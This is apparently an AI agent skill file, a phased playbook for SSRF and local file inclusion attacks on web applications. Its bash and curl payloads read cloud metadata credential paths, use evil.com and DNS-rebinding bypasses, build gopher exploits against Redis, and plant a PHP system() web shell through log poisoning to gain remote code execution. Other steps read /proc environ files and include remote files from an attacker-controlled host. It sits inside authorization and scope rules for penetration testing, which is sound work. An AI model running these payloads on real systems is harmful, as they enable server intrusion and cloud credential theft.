---
name: ssrf-lfi
description: SSRF (cloud metadata 169.254.169.254, gopher, redirects, DNS rebinding) and LFI-to-RCE (log poisoning, php filters, /proc tricks) on authorized targets.
---

# SSRF & LFI

Attack **authorized** targets via server-side request forgery and local file inclusion — with special attention to cloud metadata and RCE pivots.

---

## Scope & Authorization reminder

| Rule | Detail |
|---|---|
| Authorized targets only | Only in-scope hosts and only parameters explicitly in scope. Never probe internal infrastructure beyond what the target exposes. |
| Cloud metadata caution | Reading `169.254.169.254` is allowed ONLY if the engagement explicitly authorizes cloud metadata access. Some clouds rate-limit or log heavily. |
| No lateral pivots | Do NOT use SSRF to pivot into internal networks you are not authorized to touch. Prove the SSRF exists; do not escalate into third-party systems. |
| No destructive ops | No `rm`, no file overwriting, no service crash. Use read-only payloads. |
| Minimal read | Read config/passwd files as proof only — never dump full credentials or dump entire filesystems. |
| Log everything | Record every URL, scheme, and response snippet. |

---

## Roadmap

```
Phase 0 Identify SSRF/LFI-capable parameters
  → Phase 1 SSRF detection & scheme probing
  → Phase 2 SSRF escalation (cloud metadata, gopher, redirects)
  → Phase 3 LFI detection
  → Phase 4 LFI → RCE (log poisoning, php://, /proc)
  → Phase 5 RFI (if applicable)
  → Phase 6 Verify + evidence
```

---

## Phase 0 — Identify SSRF/LFI-capable parameters

Look for parameters that accept URLs, files, or paths:

- `url`, `fetch`, `source`, `proxy`, `redirect`, `next`, `callback`, `img`, `path`, `file`, `doc`, `template`, `include`.
- Webhooks, import features, PDF/image converters, "fetch from URL" UIs.
- Anything that renders a remote resource client-side.

```bash
# Find candidates from prior recon artifacts
grep -riEo "(url|fetch|proxy|file|path|doc|template|include)=[a-zA-Z0-9%_-]+" /tmp/recon/ | head -20
```

---

## Phase 1 — SSRF detection

Start with a harmless internal request:

```bash
# Probe internal-only service (loopback) — a response difference proves SSRF
curl -s "http://target/fetch?url=http://127.0.0.1:8080/" | head -10
curl -s "http://target/fetch?url=http://localhost:22/" | head -5

# Blind SSRF: use an OOB host you control (ngrok, or your own VPS + nc listener)
nc -lvnp 9001 &
curl -s "http://target/fetch?url=http://YOURBOX:9001/probe" &
# Check for connection in nc output — blind SSRF confirmed even without response body
```

Test scheme bypasses:

| Bypass | Payload |
|---|---|
| Protocol | `file:///etc/passwd`, `gopher://`, `dict://`, `ftp://`, `jar://`, `php://` |
| Encoding | `%5B%5D`, `http://%31%32%37.0.0.1:8080`, decimal IP `2130706433` |
| Host tricks | `127.0.0.1`, `localhost`, `0.0.0.0`, `0x7f000001`, `::1`, `127.1`, `[::]` |
| Path | `http://127.0.0.1:8080@evil.com/`, `http://evil.com@127.0.0.1:8080/` |
| Redirect chain | Point to your server that responds `302 Location: http://127.0.0.1/` |
| DNS rebinding | Use a rebind domain (e.g. `1u.ms`, `rebind.it`) so the first DNS lookup resolves to a public IP, the second to `127.0.0.1` |

---

## Phase 2 — SSRF escalation

### 2.1 Cloud metadata (only if authorized)

```bash
# AWS IMDSv1 (works only if IMDSv1 is enabled — many modern instances use v2 with token required)
curl -s "http://target/fetch?url=http://169.254.169.254/latest/meta-data/" | head -20
curl -s "http://target/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/" | head -10
# GCP / Azure metadata endpoints
curl -s -H "Metadata-Flavor: Google" "http://target/fetch?url=http://metadata.google.internal/computeMetadata/v1/" | head -20
curl -s -H "Metadata: true" "http://target/fetch?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01" | head -20
```

**Limit**: list metadata keys and read at most one instance role name as proof. Do NOT dump long-lived cloud credentials unless explicitly authorized — instead note "role X is exposed" as the finding.

### 2.2 gopher protocol (RCE via gopherus)

```bash
# If gopher:// is allowed and a redis/mysql/db is reachable internally, build a gopherus payload
gopherus --exploit redis
# Paste the generated gopher:// URL into the SSRF parameter
curl -s "http://target/fetch?url=<gopher-url>" | head -10
```

Only use to prove RCE with a harmless command (`id`). Never destructive.

### 2.3 Port scan via SSRF

```bash
# Slow internal port scan through the SSRF (timing/response-length diff)
for port in 22 80 443 3306 5432 6379 8080 9200; do
  t0=$(date +%s%N)
  curl -s -o /dev/null -m 3 "http://target/fetch?url=http://127.0.0.1:$port/"
  t1=$(date +%s%N); echo "$port $(( (t1-t0)/1000000 ))ms"
done
```

Keep it under 10 ports and low concurrency — do not scan the whole range.

---

## Phase 3 — LFI detection

```bash
# Classic path traversal
curl -s "http://target/download?file=../../../../etc/passwd" | head -5
curl -s "http://target/download?file=....//....//....//etc/passwd" | head -5
# Encoding variants
curl -s "http://target/download?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd" | head -5
curl -s "http://target/download?file=/etc/passwd%00" | head -3   # null byte (old PHP)
# Windows targets
curl -s "http://target/download?file=..%5c..%5c..%5cwindows%5cwin.ini" | head -5
# PHP wrappers (see Phase 4)
curl -s "http://target/download?file=php://filter/convert.base64-encode/resource=/etc/passwd" | head -5
```

Confirm by reading `/etc/passwd` (first 5 lines) or a benign config file. Note which wrapper/encoding works.

---

## Phase 4 — LFI → RCE

### 4.1 Log poisoning

Read logs to find your injected User-Agent / Referer:

```bash
# Read common log paths
for log in /var/log/apache2/access.log /var/log/nginx/access.log /var/log/auth.log \
  /usr/local/apache/logs/access_log /var/log/proftpd/proftpd.log; do
  curl -s "http://target/download?file=..$log" | head -3
done

# Inject a PHP payload into the log via User-Agent, then trigger RCE
curl -s -A "<?php system(\$_GET['c']); ?>" "http://target/"
curl -s "http://target/download?file=../../var/log/apache2/access.log&c=id" | head -10
```

Look for `uid=` in the response. Clean and revert — do not leave the payload behind; do not corrupt logs.

### 4.2 php:// filter

```bash
# Read source code as base64 (no RCE, but often reveals more)
curl -s "http://target/download?file=php://filter/convert.base64-encode/resource=index.php" \
  | base64 -d | head -40
# Read env/config
curl -s "http://target/download?file=php://filter/convert.base64-encode/resource=/var/www/html/config.php" \
  | base64 -d | head -30
```

If `allow_url_include=On`, try `php://input`:

```bash
curl -s -X POST --data "<?php system('id'); ?>" "http://target/download?file=php://input"
```

### 4.3 /proc tricks

```bash
curl -s "http://target/download?file=/proc/self/environ" | head -10
curl -s "http://target/download?file=/proc/self/cmdline" | head -5
curl -s "http://target/download?file=/proc/self/fd/0" | head -5
curl -s "http://target/download?file=/proc/1/environ" | head -10
# Process enumeration for injection candidates
curl -s "http://target/download?file=/proc/self/status" | head -10
```

### 4.4 Session poisoning / file upload pivots

- If sessions are file-backed (`/var/lib/php/sessions/sess_*`), inject a PHP payload into the session value via a controlled field, then include the session file.
- If upload allows arbitrary filenames, combine with LFI: upload `shell.php` via a path that's included elsewhere.

---

## Phase 5 — RFI

Only if `allow_url_include=On` / `allow_url_fopen=On` (PHP, or equivalent elsewhere):

```bash
# Host a benign PHP file on a controlled server
echo '<?php echo "RFI_OK: ".php_uname(); ?>' > /tmp/rfi.txt
python3 -m http.server 8000 &
curl -s "http://target/download?file=http://YOURBOX:8000/rfi.txt" | head -10
```

Never host an actual reverse shell; use the benign probe above. RFI is extremely rare in modern PHP but common in legacy code.

---

## Verification

| Finding | Minimum evidence |
|---|---|
| SSRF (direct) | Response body from an internal-only resource (e.g. localhost-only service, metadata key list) |
| SSRF (blind) | Outbound connection captured on your OOB listener with a timestamp and payload URL |
| Cloud metadata exposure | Screenshot/list of metadata keys and role name — never the actual credentials |
| LFI | Full path to `/etc/passwd` or config file (redact secrets) |
| LFI → RCE | Output of `id`/`whoami` from the injected payload; log path used |
| RFI | Response showing the RFI_OK output and the remote file URL |

Save all requests/responses; redact secrets and cloud tokens before reporting.

---

## Common failures

| Failure | Fix / alternative |
|---|---|
| URL parameter filtered (`localhost` blocked) | Use IP encodings (`127.1`, `0x7f000001`, decimal), DNS names like `localtest.me`, or redirect/DNS-rebinding tricks |
| Cloud metadata requires token (IMDSv2) | Note the finding as "IMDSv2 enforced — good control", try SSRF-only pivot to internal services instead |
| No outbound connection on blind SSRF | Try different schemes (`dict://`, `gopher://`), or check if the response parser treats errors as success |
| LFI returns the literal filename, not content | Try wrappers (`php://filter`), null byte, encoding variants; check if it's a **path-based** LFI vs a **filename-only** include |
| Log poisoning fails | Check log write permissions (`/proc/self/cmdline` reveals the process user); try other log paths, or use session poisoning instead |
| LFI → RCE via php://input rejected | Check `allow_url_include`; if off, use log poisoning or file upload pivot instead |
| Stuck ≥ 3 attempts | Stop; try a different parameter or a different phase (e.g. switch from SSRF to LFI). Report the block. |
| Out-of-scope internal host reachable | Do NOT enumerate it. Report "SSRF confirmed; internal host X reachable" without further probing. |

---

## Definition of done

- [ ] SSRF and/or LFI confirmed with hard evidence (internal response or file content).
- [ ] Escalation attempted where safe (cloud metadata check with proper authorization, RCE probe with harmless command).
- [ ] No destructive payloads, no full credential dumps, no lateral pivots beyond scope.
- [ ] All requests logged; secrets redacted from the report.
- [ ] Evidence saved with exact request/response pairs.
